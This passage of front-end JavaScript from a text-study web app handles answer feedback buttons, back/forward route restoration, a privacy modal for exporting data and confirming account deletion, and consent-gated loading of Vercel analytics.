                const save = row.querySelector('.answer-feedback-submit');
                const problem = row.querySelector('.answer-feedback-error');
                const label = t('shell.your_comment_optional');
                field.value = savedComment;
                field.placeholder = label;
                field.setAttribute('aria-label', label);
                save.textContent = t('shell.save');
                const cancel = () => showThanks(false);

                thumbs.forEach((thumb) => thumb.addEventListener('click', () => {
                    choice = thumb.dataset.verdict;
                    thumbs.forEach((b) => b.setAttribute('aria-pressed', String(b === thumb)));
                }));
                row.querySelector('.answer-feedback-cancel').addEventListener('click', cancel);
                field.addEventListener('keydown', (event) => {
                    if (event.key === 'Escape') {
                        event.preventDefault();
                        cancel();
                    }
                });
                save.addEventListener('click', async () => {
                    const text = field.value.trim();
                    const verdict = choice || 'comment';
                    if (verdict === 'comment' && !text) {
                        field.focus();
                        return;
                    }
                    save.disabled = true;
                    problem.hidden = true;
                    if (await editFeedback(verdict, text)) {
                        rated = choice;
                        savedComment = text;
                        showThanks(false, t('shell.your_feedback_was_updated'));
                        return;
                    }
                    save.disabled = false;
                    problem.hidden = false;
                    field.focus();
                });
                (thumbs.find((b) => b.getAttribute('aria-pressed') === 'true') || thumbs[0]).focus();
            }

            function bindEditButton() {
                root.querySelector('.answer-feedback-edit')?.addEventListener('click', openEditor);
            }

            function bindCommentButton() {
                const toggle = root.querySelector('.answer-feedback-comment-btn:not(.answer-feedback-edit)');
                if (!toggle) return;
                toggle.addEventListener('click', () => {
                    if (root.querySelector('.answer-feedback-comment-row')) {
                        closeCommentRow({ refocus: true });
                        return;
                    }
                    if (root.dataset.feedbackState === 'idle') root.dataset.feedbackState = 'commenting';
                    openCommentRow().focus();
                });
            }
            bindCommentButton();

            const buttons = Array.from(root.querySelectorAll('.answer-feedback-btn'));
            buttons.forEach((btn) => {
                btn.addEventListener('click', () => {
                    if (rated) return;
                    const verdict = btn.dataset.verdict;
                    rated = verdict;
                    buttons.forEach((b) => b.setAttribute('aria-pressed', String(b === btn)));
                    buttons.forEach((b) => { b.disabled = true; });

                    // Submit the bare verdict immediately so a reader who never
                    // fills in the optional comment (the common case) is still
                    // counted — waiting on the comment box risked losing the
                    // verdict entirely to abandonment.
                    ratingSaved = submitFeedback(verdict, '').then((result) => {
                        if (result.id) rowId = result.id;
                        return result;
                    });

                    // Either thumb: the green thanks, with "Add a comment" for a
                    // few seconds (a thumbs-down's box asks what went wrong).
                    showThanks(true);
                });
            });
        }

        // Asking sets currentView to 'ask' while the answer is only a panel
        // over the page; once it closes (conversation-ui.js closePanel), the
        // page underneath gets its view back (bookmark button, title, the
        // reader's scroll-synced URL).
        function restoreShownView() {
            const shown = appState.shownView;
            if (!shown || appState.currentView === shown.view) return;
            appState.currentView = shown.view;
            window.ShelahState?.setState({ currentView: shown.view });
            updateBookmarkButton();
            syncDocumentTitle();
        }

        // Whether the page `route` names is the one already on screen, e.g.
        // Back off an answer, a conversation or a calendar day: the page
        // under it stays as it was instead of being blanked and refetched
        // (a text losing its scroll position and loaded sections).
        function routeViewOnScreen(route) {
            const shown = appState.shownView;
            if (!shown) return false;
            // An answer is a panel over the page, never the page itself.
            if (route.chat || route.a) return false;
            if (route.text) {
                return shown.type === 'text' && getCurrentTextPayloadChain()
                    .some((chunk) => chunk?.ref && textRefWithin(route.text, chunk.ref));
            }
            if (route.prayer) return shown.type === 'prayer' && shown.value === route.prayer;
            // The same service, whichever of its sections the URL names.
            if (route.siddur) return shown.type === 'siddur' && Boolean(window.ShelahSiddur?.isShowing(route.siddur));
            if (route.community) return shown.type === 'community' && shown.value === route.community;
            if (route.history) return shown.type === 'history';
            return shown.type === 'home';
        }

        // ─── Privacy & Data modal (self-serve data request) ────────────────────
        // Guards the delete-account request: closing the modal (backdrop
        // click / Escape / Close button) or resubmitting must not abandon
        // an in-flight irreversible delete request -- see
        // handlePrivacyDeleteAccount() below.
        let privacyDeleteInFlight = false;
        let privacyDataModalTrigger = null;

        // Trusted, static icon markup only -- never combined with dynamic
        // data via innerHTML (the message text is always set separately via
        // textContent below) so this stays injection-safe even though the
        // source strings here are already backend-controlled, not raw user
        // input.
        const _PRIVACY_STATUS_ICONS = {
            success: phosphorPathMarkup('check-circle'),
            problem: phosphorPathMarkup('warning-circle'),
        };
        const _PRIVACY_STATUS_KINDS = new Set(['pending', 'success', 'warning', 'error']);

        // Renders the export/delete status regions as a proper alert box
        // (icon + message) instead of plain gray text, and is the single
        // place that maps outcome -> visual treatment so export and delete
        // stay consistent. kind is '' to clear, or one of
        // pending/success/warning/error.
        function _setPrivacyStatus(el, kind, message) {
            if (!el) return;
            if (!kind || !message) {
                el.className = 'hidden';
                el.innerHTML = '';
                return;
            }
            // .privacy-status (the modal's <style>) tints by data-kind.
            el.className = 'privacy-status';
            el.dataset.kind = _PRIVACY_STATUS_KINDS.has(kind) ? kind : 'pending';
            let iconPath = _PRIVACY_STATUS_ICONS.problem;
            if (kind === 'success') iconPath = _PRIVACY_STATUS_ICONS.success;
            else if (kind === 'pending') iconPath = '';
            el.innerHTML = (iconPath
                ? `<svg viewBox="0 0 256 256" fill="currentColor" aria-hidden="true">${iconPath}</svg>`
                : '') + '<span></span>';
            el.querySelector('span').textContent = message;
        }

        function openPrivacyDataModal() {
            closeUserProfileMenu();
            const modal = /** @type {HTMLDialogElement | null} */ (document.getElementById('privacyDataModal'));
            if (!modal) return;
            const exportStatus = document.getElementById('privacyDataExportStatus');
            const deleteStatus = document.getElementById('privacyDeleteStatus');
            const confirmInput = /** @type {HTMLInputElement | null} */ (document.getElementById('privacyDeleteConfirmInput'));
            const deleteBtn = /** @type {HTMLButtonElement | null} */ (document.getElementById('privacyDeleteAccountBtn'));
            _setPrivacyStatus(exportStatus, '', '');
            _setPrivacyStatus(deleteStatus, '', '');
            if (confirmInput) { confirmInput.value = ''; confirmInput.disabled = false; }
            if (deleteBtn) deleteBtn.disabled = true;
            privacyDataModalTrigger = document.activeElement;
            modal.style.display = 'flex';
            presentEl(modal, modalMotion(modal));
            const closeBtn = document.getElementById('privacyDataModalCloseBtn');
            if (closeBtn) closeBtn.focus();
        }

        function closePrivacyDataModal() {
            // A delete request is in flight (already committed server-side,
            // irreversible) -- ignore backdrop/Escape/Close attempts so the
            // status message stays visible until it resolves. See the
            // frontend-ux-safety review that flagged this modal closing out
            // from under a pending destructive request.
            if (privacyDeleteInFlight) return;
            const modal = /** @type {HTMLDialogElement | null} */ (document.getElementById('privacyDataModal'));
            if (!modal) return;
            dismissEl(modal, { ...modalMotion(modal), onHidden: () => { modal.style.display = 'none'; } });
            if (privacyDataModalTrigger && typeof privacyDataModalTrigger.focus === 'function') {
                privacyDataModalTrigger.focus();
            }
            privacyDataModalTrigger = null;
        }

        // The word the dialog asks for follows the UI language; English
        // DELETE is accepted in every language. Case-insensitive (Latin,
        // Cyrillic); Hebrew and Arabic have no case.
        function privacyDeleteWordMatches(value) {
            const typed = String(value || '').trim().toLocaleLowerCase();
            if (!typed) return false;
            const shown = (document.getElementById('privacyDeleteWord')?.textContent || '').trim().toLocaleLowerCase();
            return typed === 'delete' || (shown !== '' && typed === shown);
        }

        function handlePrivacyDeleteConfirmInput() {
            const confirmInput = /** @type {HTMLInputElement | null} */ (document.getElementById('privacyDeleteConfirmInput'));
            const deleteBtn = /** @type {HTMLButtonElement | null} */ (document.getElementById('privacyDeleteAccountBtn'));
            if (!confirmInput || !deleteBtn) return;
            deleteBtn.disabled = !privacyDeleteWordMatches(confirmInput.value);
        }

        // What this browser keeps on its own (recent history, the shelf,
        // settings), so the download covers it alongside the server's copy.
        function privacyLocalExport() {
            const shelf = getShelfData();
            let settings = {};
            try { settings = JSON.parse(localStorage.getItem(APP_PREFS_KEY) || '{}'); } catch { /* unreadable */ }
            return {
                recent_history: shelf.recent,
                shelf_bookmarks: shelf.bookmarks,
                notes: shelf.notes,
                study_tracks: shelf.tracks,
                settings,
            };
        }

        async function handlePrivacyDataExport() {
            const statusEl = document.getElementById('privacyDataExportStatus');
            const btn = /** @type {HTMLButtonElement | null} */ (document.getElementById('privacyDataExportBtn'));
            if (btn) btn.disabled = true;
            _setPrivacyStatus(statusEl, 'pending', t('shell.privacy_preparing_download'));
            try {
                const headers = await authHeaders({ Accept: 'application/json' });
                const response = await fetch('/api/user/data-export', { headers });
                if (!response.ok) {
                    throw new Error(`Export failed (${response.status})`);
                }
                const payload = await response.json();
                payload.this_device = privacyLocalExport();
                const blob = new Blob([JSON.stringify(payload, null, 2)], { type: 'application/json' });
                const blobUrl = URL.createObjectURL(blob);
                const link = document.createElement('a');
                link.href = blobUrl;
                link.download = `shelah-data-export-${new Date().toISOString().slice(0, 10)}.json`;
                document.body.appendChild(link);
                link.click();
                link.remove();
                URL.revokeObjectURL(blobUrl);
                const failedCategories = payload?.partial_errors
                    ? Object.keys(payload.partial_errors)
                    : [];
                if (failedCategories.length) {
                    _setPrivacyStatus(statusEl, 'warning', t('shell.privacy_download_partial', { categories: failedCategories.join(', ') }));
                } else {
                    _setPrivacyStatus(statusEl, 'success', t('shell.privacy_download_started'));
                }
            } catch (err) {
                console.error('Data export failed:', err);
                _setPrivacyStatus(statusEl, 'error', t('shell.privacy_download_failed'));
            } finally {
                if (btn) btn.disabled = false;
            }
        }

        // What a delete-account reply that is anything short of full success
        // means for the reader: the server's own message, else which part of
        // the account is left over.
        function privacyDeleteFailureMessage(response, body) {
            const failedTables = body?.table_errors ? Object.keys(body.table_errors) : [];
            let detail = '';
            if (failedTables.length) {
                detail = ` ${t('shell.privacy_failed_categories', { categories: failedTables.join(', ') })}`;
            } else if (body?.clerk_error) {
                detail = ` ${t('shell.privacy_signin_deletion_failed')}`;
            }
            return body?.error || `Delete incomplete (${response.status})${detail}`;
        }

        async function requestAccountDeletion() {
            const headers = await authHeaders({ 'Content-Type': 'application/json' });
            const response = await fetch('/api/user/delete-account', {
                method: 'POST',
                headers,
                body: JSON.stringify({ confirmation: 'DELETE' }),
            });
            const body = await response.json().catch(() => ({}));

            // The backend only reports full success (ok: true) once every
            // Supabase table AND the Clerk identity are confirmed deleted
            // -- a 200 with ok:false, or any 207, means something is left
            // over (see backend/routes_privacy.py::delete_account). Do
            // NOT sign the user out or redirect on anything less than
            // that, and never close the modal before showing why.
            if (!response.ok || body?.ok !== true) {
                throw new Error(privacyDeleteFailureMessage(response, body));
            }
        }

        async function handlePrivacyDeleteAccount() {
            const confirmInput = /** @type {HTMLInputElement | null} */ (document.getElementById('privacyDeleteConfirmInput'));
            const statusEl = document.getElementById('privacyDeleteStatus');
            const deleteBtn = /** @type {HTMLButtonElement | null} */ (document.getElementById('privacyDeleteAccountBtn'));
            if (!privacyDeleteWordMatches(confirmInput?.value)) return;
            if (privacyDeleteInFlight) return;

            privacyDeleteInFlight = true;
            if (deleteBtn) deleteBtn.disabled = true;
            if (confirmInput) confirmInput.disabled = true;
            _setPrivacyStatus(statusEl, 'pending', t('shell.privacy_deleting_account'));

            try {
                await requestAccountDeletion();

                // Deletion is fully confirmed at this point -- close the
                // modal now. handleSignOut() is wrapped separately: if it
                // throws (e.g. the Clerk client session is already invalid
                // since the identity was just deleted server-side), that is
                // not a deletion failure and must not land an error message
                // in a modal the user can no longer see (see the
                // frontend-ux-safety finding this replaced).
                closePrivacyDataModal();
                try {
                    await handleSignOut();
                } catch (signOutErr) {
                    console.error('Post-deletion sign-out failed (account already deleted):', signOutErr);
                }
                window.location.assign('/');
            } catch (/** @type {any} */ err) {
                console.error('Account deletion failed:', err);
                _setPrivacyStatus(statusEl, 'error', t('shell.privacy_delete_incomplete', { message: err.message }));
            } finally {
                privacyDeleteInFlight = false;
                if (deleteBtn) deleteBtn.disabled = !privacyDeleteWordMatches(confirmInput?.value);
                if (confirmInput) confirmInput.disabled = false;
            }
        }

        // Allow closing modal with Escape key
        document.addEventListener('keydown', (e) => {
            if (e.altKey && e.shiftKey && e.key.toLowerCase() === 'i') {
                e.preventDefault();
                openDevtoolsInspector();
                return;
            }

            if (e.key === 'Escape') {
                closeSettingsMenu();
                closeReaderSettingsPanel();
                closeTextsMenu();
                // chapterGridModal is a native <dialog> — its own 'cancel'
                // listener (see closeChapterGrid's registration) already
                // handles Escape; calling closeChapterGrid() here too would
                // double-fire on every Escape press.
                closeMobilePanels();
                closeDevtoolsInspector();
                closePrivacyDataModal();
            }
        });

        // Analytics consent gate. Vercel Web
        // Analytics is cookieless and stores no cross-site identifier, but
        // it's still gated behind explicit opt-in rather than loaded by
        // default, matching the consent-first stance the rest of the app takes
        // on non-essential scripts.
        const ANALYTICS_CONSENT_KEY = "Sh'elahAnalyticsConsent";

        function loadVercelAnalytics() {
            if (document.getElementById('vercelAnalyticsScript')) return;
            const script = document.createElement('script');
            script.id = 'vercelAnalyticsScript';
            script.src = '/_vercel/insights/script.js';
            script.defer = true;
            document.body.appendChild(script);
            // Speed Insights is measurement too: it waits for the same consent.
            if (document.getElementById('vercelSpeedInsightsScript')) return;
            window.si = window.si || function () { (window.siq = window.siq || []).push(arguments); };
            const speed = document.createElement('script');
            speed.id = 'vercelSpeedInsightsScript';
            speed.src = '/_vercel/speed-insights/script.js';
            speed.defer = true;
            document.body.appendChild(speed);
        }

        // Custom events (Vercel Web Analytics), sent only after the visitor
        // accepted analytics. Every field is a fixed label: never question
        // text, a place, or anything the visitor typed. Before the script
        // arrives the calls queue in window.vaq, the way @vercel/analytics does.
        function trackEvent(name, data = {}) {
            try {
                if (localStorage.getItem(ANALYTICS_CONSENT_KEY) !== 'granted') return;
            } catch { return; }
            const w = /** @type {any} */ (window);
            w.va = w.va || function () { (w.vaq = w.vaq || []).push(arguments); };
            w.va('event', { name, data });
        }
        window.ShelahAnalytics = { track: trackEvent };

        function initAnalyticsConsent() {
            const banner = document.getElementById('analyticsConsentBanner');
            if (!banner) return;
            const stored = localStorage.getItem(ANALYTICS_CONSENT_KEY);
            if (stored === 'granted' || stored === 'denied') {
                banner.classList.add('hidden');
                if (stored === 'granted') loadVercelAnalytics();
                return;
            }

            // Already on screen (it is part of the HTML); fades out on either
            // choice instead of vanishing in a single frame.
            banner.classList.remove('hidden');
            // Its height is the room the site footer leaves under its links
            // while it is up (index.html .site-footer), so it never covers them.
            const measureBanner = () => {
                const height = Math.ceil(banner.getBoundingClientRect().height);
                if (height > 0) document.documentElement.style.setProperty('--consent-banner-h', `${height}px`);
            };
            measureBanner();
            if (typeof ResizeObserver === 'function') new ResizeObserver(measureBanner).observe(banner);
            document.getElementById('analyticsConsentAccept')?.addEventListener('click', () => {
                localStorage.setItem(ANALYTICS_CONSENT_KEY, 'granted');
                dismissEl(banner, { preset: 'fade' });
                loadVercelAnalytics();
            });
            document.getElementById('analyticsConsentDecline')?.addEventListener('click', () => {
                localStorage.setItem(ANALYTICS_CONSENT_KEY, 'denied');
                dismissEl(banner, { preset: 'fade' });
            });
        }
        initAnalyticsConsent();

        // Single dispatcher driven by router.js: called once on initial page
        // load (isInitial: true, from main.js) and again on every
        // popstate (back/forward). `isInitial` suppresses the "no view key"
        // fallbacks (goHome / closing the calendar) on first load, since the
        // homepage/no-overlay state is already the default DOM state --
        // running them anyway would just be redundant, not incorrect.
        //
        // main.js makes the initial call as soon as the module runs, which is
        // BEFORE DOMContentLoaded -- i.e. before hydratePreferences() has
        // loaded the visitor's stored prefs. Opening a view that early renders
        // (and saves) the default prefs over the stored ones, so the initial
        // call is parked until hydratePreferences() finishes and replays it.
        // (preferencesHydrated / pendingInitialRoute are declared at the top of
        // this script so a throw anywhere above can't leave them in the TDZ.)

        // `direction` ("back" | "forward" | null): how a Back/Forward moved,
        // from the router; the view transition (swapView) goes that way.
        function routeOpensView(route) {
            return ['text', 'prayer', 'siddur', 'community', 'chat', 'a', 'history', 'date', 'conversation', 'auth']
                .some((key) => Boolean(route[key]));
        }

        function hydrateRoute(route, { isInitial = false, direction = null, saved = null, left = null } = {}) {
            route = route || {};
            if (isInitial && !preferencesHydrated) {
                pendingInitialRoute = route;
                return;
            }
            // A deep link builds its view from script: after the full stylesheet
            // has applied (the server-rendered first paint is already on screen).
            if (isInitial && window.ShelahStyles && !window.ShelahStyles.done && routeOpensView(route)) {
                void window.ShelahStyles.ready.then(() => hydrateRoute(route, { isInitial: true }));
                return;
            }
            // The views opened below swap synchronously, inside this call.
            _viewNavDirection = 'forward';
            if (isInitial) _viewNavDirection = null;
            else if (direction === 'back') _viewNavDirection = 'back';
            _viewScrollSaveOff = true;
            try {
                hydrateRouteViews(route, { isInitial, restoreScroll: saved?.viewScroll || null, left });
            } finally {
                _viewNavDirection = 'forward';
                _viewScrollSaveOff = false;
            }
        }

        // Back/Forward onto the page already on screen: put it back as it was
        // rather than blanking and refetching it.
        function restoreOnScreenRouteView(route, restoreScroll, left) {
            restoreShownView();
            // Back/Forward within one continuous text (the section named
            // still loaded): to where that entry was left. Opening or
            // closing an overlay (an answer, a conversation, a calendar
            // day) leaves the page under it as it is.
            const overlayMoved = ['chat', 'a', 'conversation', 'date', 'auth'].some((key) => (route[key] || null) !== (left?.[key] || null));
            if (route.text && left?.text && !overlayMoved) restoreViewScroll(restoreScroll, 'text');
            if (route.siddur && !overlayMoved) window.ShelahSiddur?.scrollTo(route.siddur);
        }

        // Opens the one page the route names (the first of text, prayer, siddur,
        // community, chat, answer, history); a route naming none goes home,
        // except on first load when home is already what is on screen.
        function openRouteView(route, isInitial, restoreScroll) {
            if (route.text) {
                // A link names the exact section to show: /text/Genesis.1 is
                // chapter 1, not a request to pick a chapter from the grid a
                // library click on "Genesis" opens.
                void readText(route.text, { fromRoute: true, skipNavigationGrid: true, restoreScroll });
            } else if (route.prayer) {
                void displayPrayer(route.prayer, { fromRoute: true, restoreScroll });
            } else if (route.siddur) {
                void displaySiddur(route.siddur, { fromRoute: true, restoreScroll });
            } else if (route.community) {
                void displayCommunity(route.community, { fromRoute: true, restoreScroll });
            } else if (route.chat) {
                void hydrateChatId(route.chat);
            } else if (route.a) {
                void hydratePublicAnswer(route.a);
            } else if (route.history) {
                displayAskHistoryPage({ fromRoute: true, query: route.q || '' });
            } else if (!isInitial) {
                void goHome({ fromRoute: true }).then(() => restoreViewScroll(restoreScroll, 'home'));
            }
        }

        function hydrateRouteViews(route, { isInitial, restoreScroll, left = null }) {
            // Display keys first, so a text/prayer opened below renders with
            // them instead of re-rendering afterwards.
            if (applyRouteDisplayPrefs(route)) {
                syncPrefsInputsFromState();
                applyReaderPreferences();
            }
            if (!isInitial && routeViewOnScreen(route)) {
                restoreOnScreenRouteView(route, restoreScroll, left);
            } else {
                openRouteView(route, isInitial, restoreScroll);
            }

            if (route.date) {
                hydrateCalendarDate(route.date);
            } else if (!isInitial) {
                window.closeCalendarModal?.();
            }

            // conversation/cv: static/js/conversation-ui.js opens, resizes or
            // closes the conversation panel to match (an answer's chat/a
            // keeps it on the answer hydrateChatId/hydratePublicAnswer show).
            window.ShelahConversationUI?.hydrate(route, { isInitial });

            // auth: the Clerk sign-in / profile modal over it all.
            syncAuthRoute(route);
        }
        window.hydrateRoute = hydrateRoute;
